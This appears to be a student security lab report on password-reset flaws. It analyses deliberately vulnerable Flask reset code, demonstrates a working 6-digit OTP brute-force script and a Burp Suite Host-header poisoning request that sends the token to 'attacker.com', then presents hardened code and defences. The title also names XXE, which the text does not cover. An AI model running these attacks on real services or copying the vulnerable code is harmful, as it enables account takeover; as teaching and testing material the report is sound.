Password Reset Vulnerabilities & XXE Attacks

# Question 1: Password Reset Vulnerabilities — Token Analysis, Brute-Force & Host Header Injection

## Part A(i) — Email-Token Reset Flow (0.5 Mark)

### Five-Step Password Reset Flow

When a user initiates a password reset, the application follows these five steps:

1. **Request** — The user submits their registered email address through the forgot-password form. The server looks up the email in the database to verify the account exists before proceeding.

2. **Generate** — The server generates a unique, cryptographically secure random token (e.g., using `secrets.token_urlsafe(32)` in Python) that is tied to the user's account and cannot be predicted or guessed by an attacker.

3. **Store** — The token (or its hash) is saved server-side in the database alongside the associated user ID, a creation timestamp, an expiry time (typically 15–30 minutes), and a `used` flag initialized to `False`.

4. **Send** — A reset link containing the raw token as a URL query parameter (e.g., `https://myapp.com/reset?token=<token>`) is sent to the user's registered email address. Only the rightful owner of the mailbox can receive it.

5. **Validate** — When the user clicks the link, the server receives the token, hashes it, looks it up in the database, and checks three conditions before allowing the password change: (a) the token exists, (b) it has not expired, and (c) it has not already been used. After a successful reset, the token is immediately invalidated.

### Two Security Properties the Stored Token Must Satisfy

| Property | Description |
|---|---|
| **Unpredictability (Cryptographic Randomness)** | The token must be generated using a cryptographically secure pseudorandom number generator (CSPRNG), making it statistically impossible to guess or brute-force. It must NOT be derived from predictable inputs such as timestamps, email addresses, or sequential IDs. |
| **Single-Use with Explicit Expiry** | The token must be invalidated immediately after it is used once, and must carry a short expiry window (e.g., 15 minutes). This prevents replay attacks where an attacker who intercepts a token at a later time can still use it. |

## Part A(ii) — Analyse the Vulnerable Reset Code (1 Mark)

### The Vulnerable Code (Flask/Python)

```python
@app.route("/forgot", methods=["POST"])
def forgot():
    email = request.form["email"]
    user = db.get_user(email)
    if not user:
        return "No such user", 404                          # Line A
    token = hashlib.md5(                                    # Line B
        (email + str(int(time.time()))).encode()            # Line C
    ).hexdigest()
    db.save_token(user.id, token, expires=None)             # Line D
    link = f"http://{request.host}/reset?token={token}"    # Line E
    send_email(email, link)
    return "Reset link sent"
```

### Four Distinct Vulnerability Classes

#### Vulnerability 1 — Weak / Predictable Token Generation

| Field | Detail |
|---|---|
| **Vulnerability Class** | Insecure Randomness / Predictable Token (CWE-330) |
| **Responsible Line(s)** | `token = hashlib.md5((email + str(int(time.time()))).encode()).hexdigest()` |
| **Why It Is Exploitable** | MD5 is a deterministic hash function, not a cryptographically secure random number generator. Both inputs — the user's email address (often publicly known) and the Unix timestamp (an integer accurate to the second) — are easily guessable or enumerable. An attacker who knows the victim's email and the approximate time of the reset request can compute the exact token without any server interaction, gaining full account takeover. |

**Secure Fix:**
```python
# BEFORE (Vulnerable)
token = hashlib.md5((email + str(int(time.time()))).encode()).hexdigest()

# AFTER (Secure)
import secrets
token = secrets.token_urlsafe(32)   # 256-bit CSPRNG — unpredictable
```

#### Vulnerability 2 — No Token Expiry (Infinite Token Lifetime)

| Field | Detail |
|---|---|
| **Vulnerability Class** | Missing Token Expiration (CWE-613) |
| **Responsible Line(s)** | `db.save_token(user.id, token, expires=None)` |
| **Why It Is Exploitable** | Passing `expires=None` means the token is stored with no expiry timestamp. Once issued, the token remains valid indefinitely. If an attacker intercepts the reset email days, weeks, or even months later (e.g., through email forwarding rules, mailbox compromise, or log leakage), they can still use the token to take over the account with no time pressure. |

**Secure Fix:**
```python
# BEFORE (Vulnerable)
db.save_token(user.id, token, expires=None)

# AFTER (Secure)
import time
expires_at = time.time() + 900       # Token valid for 15 minutes only
db.save_token(user.id, token, expires=expires_at)
```

#### Vulnerability 3 — Host Header Injection

| Field | Detail |
|---|---|
| **Vulnerability Class** | Host Header Injection / Password Reset Poisoning (CWE-20) |
| **Responsible Line(s)** | `link = f"http://{request.host}/reset?token={token}"` |
| **Why It Is Exploitable** | The `request.host` value is taken directly from the incoming HTTP `Host` header, which is fully controlled by the client (attacker). An attacker can intercept or craft a forgot-password POST request and set the `Host` header to a domain they control (e.g., `attacker.webhook.site`). The server then constructs the reset link as `http://attacker.webhook.site/reset?token=<token>` and emails it to the victim. When the victim clicks the link, the valid reset token is sent to the attacker's server, enabling account takeover — even if the token itself is cryptographically strong. |

**Secure Fix:**
```python
# BEFORE (Vulnerable)
link = f"http://{request.host}/reset?token={token}"

# AFTER (Secure)
BASE_URL = "https://myapp.example.com"       # Hardcoded — never from request
link = f"{BASE_URL}/reset?token={token}"
```

#### Vulnerability 4 — User Enumeration via Differential Response

| Field | Detail |
|---|---|
| **Vulnerability Class** | User Enumeration / Information Disclosure (CWE-204) |
| **Responsible Line(s)** | `if not user: return "No such user", 404` |
| **Why It Is Exploitable** | When an email is not found in the database, the endpoint returns a distinct HTTP 404 response with the message "No such user". This allows an attacker to systematically submit email addresses and determine which ones are registered in the system by observing the difference between a 200 and 404 response. This enables targeted phishing, credential stuffing, and social engineering attacks against confirmed registered users. |

**Secure Fix:**
```python
# BEFORE (Vulnerable)
if not user:
    return "No such user", 404

# AFTER (Secure)
if not user:
    return "If that email exists, a reset link has been sent.", 200
# Same message and status code regardless of whether user exists
```

# **Part B — Practical Exploitation**

## **Part B(i) — Reproducing the Vulnerable Endpoint (0.5 Mark)**

A vulnerable Flask application was deployed locally on the Kali Linux attacker machine. The application implements the insecure password reset endpoint as described in Part A, running on port 5000\.

| Detail | Value |
| :---- | :---- |
| **Application** | Vulnerable Flask Password Reset App |
| **Attacker Machine** | TandinKali (Kali Linux VM) |
| **Target/Victim** | Flask app on localhost (same machine) |
| **Running URL** | http://127.0.0.1:5000 |
| **External URL** | http://10.0.2.15:5000 |

![alt text](<ss/Screenshot from 2026-05-24 15-52-54.png>)

*Figure 1 — Flask vulnerable application running on http://127.0.0.1:5000*

## **Part B(ii) — Brute-Forcing the 6-Digit OTP Endpoint (1 Mark)**

The /verify endpoint was modified to accept a 6-digit numeric OTP with no rate limiting. A Python script using the requests library was written to iterate through all 1,000,000 possible OTP values (000000–999999), POSTing each candidate to the verification endpoint and stopping on an HTTP 200 response containing 'password reset allowed'.

### **Brute-Force Script**

import requests  \# HTTP library for sending POST requests

import time      \# For measuring elapsed time

TARGET\_URL \= "http://127.0.0.1:5000/verify"

start\_time \= time.time()

for i in range(1000000):

    otp \= f"{i:06d}"  \# Format as 6-digit string with leading zeros

    response \= requests.post(TARGET\_URL, data={"otp": otp})

    if "password reset allowed" in response.text:

        elapsed \= time.time() \- start\_time

        print(f"\[+\] SUCCESS\! OTP FOUND: {otp}")

        print(f"\[+\] Time elapsed: {elapsed:.2f} seconds")

        break

### **Results**

| Result | Value |
| :---- | :---- |
| **OTP Recovered** | 123456 |
| **Server Response** | password reset allowed (HTTP 200\) |
| **Time Elapsed** | 610.59 seconds (\~10 minutes) |
| **Total Attempts** | \~123,456 requests |
| **Rate Limiting Detected** | None — all requests accepted |

![alt text](<ss/Screenshot from 2026-05-24 15-55-51.png>)

*Figure 2 — Brute-force script final output showing recovered OTP 123456 and elapsed time*

## **Part B(iii) — Host Header Injection via Burp Suite (1 Mark)**

Using Burp Suite Community Edition v2026.2.3 as an intercepting proxy, a legitimate forgot-password POST request was captured and the Host header was modified to point to an attacker-controlled domain. The application used this header to construct the password reset URL sent to the victim.

### **Step 1 — Original Intercepted Request (Figure 3a)**

The original POST request to /forgot was intercepted by Burp Suite with the legitimate Host header:

POST /forgot HTTP/1.1

Host: 127.0.0.1:5000

Content-Type: application/x-www-form-urlencoded

email=victim@example.com

![alt text](<ss/Screenshot from 2026-05-24 15-54-58.png>)

*Figure 3a — Original intercepted POST /forgot request with legitimate Host: 127.0.0.1:5000*

### **Step 2 — Modified Request with Poisoned Host Header (Figure 3b)**

The Host header was changed to attacker.com in the Burp Suite request editor before forwarding:

POST /forgot HTTP/1.1

Host: attacker.com

Content-Type: application/x-www-form-urlencoded

email=victim@example.com

![alt text](<ss/Screenshot from 2026-05-24 15-54-27.png>)

*Figure 3b — Modified request with poisoned Host: attacker.com*

### **Step 3 — Poisoned Reset Link in Response (Figure 3c)**

After forwarding the modified request, the server returned a reset URL pointing to the attacker's domain:

Reset link sent: http://attacker.com/reset?token=5b0cb5d1c411fa2ee2ebbc1a08602bc5

![alt text](<ss/Screenshot from 2026-05-24 16-19-15.png>)

*Figure 3c — Server response containing poisoned reset link pointing to attacker.com*

### **Step 4 — Token Captured at Attacker Listener (Figure 3d)**

To demonstrate token capture, the attack was repeated with the Host header set to 127.0.0.1:9999 (a local netcat listener simulating the attacker's server). The reset link — including the full token — was directed to the listener:

Reset link sent: http://127.0.0.1:9999/reset?token=5b0cb5d1c411fa2ee2ebbc1a08602bc5

![alt text](<ss/Screenshot from 2026-05-24 16-19-48.png>)

*Figure 3d — Poisoned reset link with token directed to attacker listener on port 9999*

### **Why This Attack Works Even When the Token Is Cryptographically Strong**

Host Header Injection is effective regardless of token strength because the attack does not require the token to be guessable or breakable. The vulnerability lies in how the reset URL is constructed: the server trusts the HTTP Host header — which is fully controlled by the client (or a proxy) — to determine the base URL for the reset link. Even if the token is a 256-bit cryptographically secure random value, the victim receives an email containing a link that resolves to the attacker's domain. When the victim clicks the link, their browser sends the valid token to the attacker's server, not the legitimate application. The attacker captures the token and can then submit it to the real reset endpoint, taking over the account without ever needing to break or predict the token itself.

## Part C — Secure Re-implementation
 
## Part C(i) — Hardened Token Generation Code (0.5 Mark)
 
The vulnerable Flask endpoint was rewritten to address all four vulnerability classes identified in Part A. The secure implementation (`secure_reset.py`, running on port 5001) incorporates the following changes:
 
### Code Annotations
 
| Code Change | Security Annotation |
|---|---|
| `import secrets` | Replaces MD5 — secrets module uses OS-level CSPRNG, producing unpredictable tokens |
| `import hashlib` | Used to SHA-256 hash tokens before storage — raw token never persists on disk |
| `BASE_URL = "http://127.0.0.1:5000"` | Fixed hardcoded base URL — not derived from `request.headers['Host']`, eliminating Host Header Injection |
| `is_rate_limited(ip)` | Max 5 requests/min per IP using sliding window — prevents brute-force attacks |
| `return "If that email exists..."` | Uniform response regardless of email existence — prevents email enumeration |
| `raw_token = secrets.token_urlsafe(32)` | 256-bit cryptographically secure random token — replaces predictable MD5(email) |
| `hashed = hashlib.sha256(raw_token.encode()).hexdigest()` | SHA-256 hash stored instead of raw token — token theft from DB doesn't enable reset |
| `'expiry': time.time() + 900` | 15-minute expiry enforced — tokens cannot be replayed indefinitely |
| `'used': False / token_store[hashed]['used'] = True` | Single-use flag — token invalidated immediately after first successful use |
| `reset_url = f"{BASE_URL}/reset?token={raw_token}"` | URL built from fixed BASE_URL only — Host header completely ignored |
  
### Full Secure Source Code
 
![alt text](<ss/Screenshot from 2026-05-24 16-55-40.png>)

![alt text](<ss/Screenshot from 2026-05-24 16-55-57.png>)

![alt text](<ss/Screenshot from 2026-05-24 16-56-03.png>)
  
### Live Security Test Results
 
| Test Performed | Result | Fix Verified |
|---|---|---|
| Token generation | 43-char URL-safe random string | Cryptographically secure randomness |
| First token use | `Password reset successful` | Token works exactly once |
| Second token use | `Token already used` | Single-use semantics enforced |
| `Host: attacker.com` sent | URL still shows `127.0.0.1:5000` | Host Header Injection fixed |
| 6 rapid requests | Attempts 5–6 blocked with uniform message | Rate limiting + anti-enumeration |

![alt text](<ss/Screenshot from 2026-05-24 16-55-01.png>)
  
## Part C(ii) — Three Operational Defences (0.5 Mark)
 
In addition to the code-level fixes above, the following three operational and infrastructure-level defences are recommended to further harden the password reset functionality against attack.
  
### Defence 1: Rate Limiting
 
Rate limiting restricts how many password reset requests a single IP address can make within a given time window (e.g., 5 requests per minute as implemented in `secure_reset.py`).
 
**What it prevents:** Without this control, an attacker can submit millions of OTP guesses or token brute-force attempts per minute — as demonstrated in Part B(ii), where 123,456 requests were accepted without any throttling, recovering the OTP in approximately 10 minutes. With rate limiting enforced at both the application layer and the WAF/load balancer, the same attack would take over 3 years, making it computationally infeasible. Rate limiting also protects against denial-of-service via token-store exhaustion and reduces server load during automated attacks.
 
### Defence 2: Response Uniformity to Prevent Email Enumeration
 
Response uniformity ensures the application returns an identical response regardless of whether the submitted email address exists in the database.
 
**What it prevents:** Without this control, an attacker can submit thousands of email addresses and use the differing responses (`"Email not found"` vs `"Reset link sent"`) to build a list of valid registered accounts. This list can then be used for targeted phishing, credential stuffing, or social engineering attacks. By always returning `"If that email exists, a reset link has been sent."` — whether the email is registered or not — the application reveals no information about its user base. This is implemented in `secure_reset.py` for both the rate-limited path and the missing-email path, ensuring consistent behaviour in all cases.
  
### Defence 3: Audit Logging, Monitoring & WAF Rules
 
Comprehensive audit logging records every password reset request with timestamp, source IP address, target email, and outcome (success/failure/rate-limited).
 
**What it prevents:** When combined with a Security Information and Event Management (SIEM) system or a Web Application Firewall (WAF), these logs enable real-time detection of attack patterns — for example, alerting when a single IP submits more than 10 reset requests per hour, or when sequential OTP values are detected in rapid succession. WAF rules can automatically block offending IPs, throttle suspicious traffic, and flag anomalous behaviour for human review. Audit logs also provide forensic evidence after a breach, allowing security teams to reconstruct exactly which accounts were targeted, when, and from where — supporting incident response, regulatory compliance, and future hardening decisions.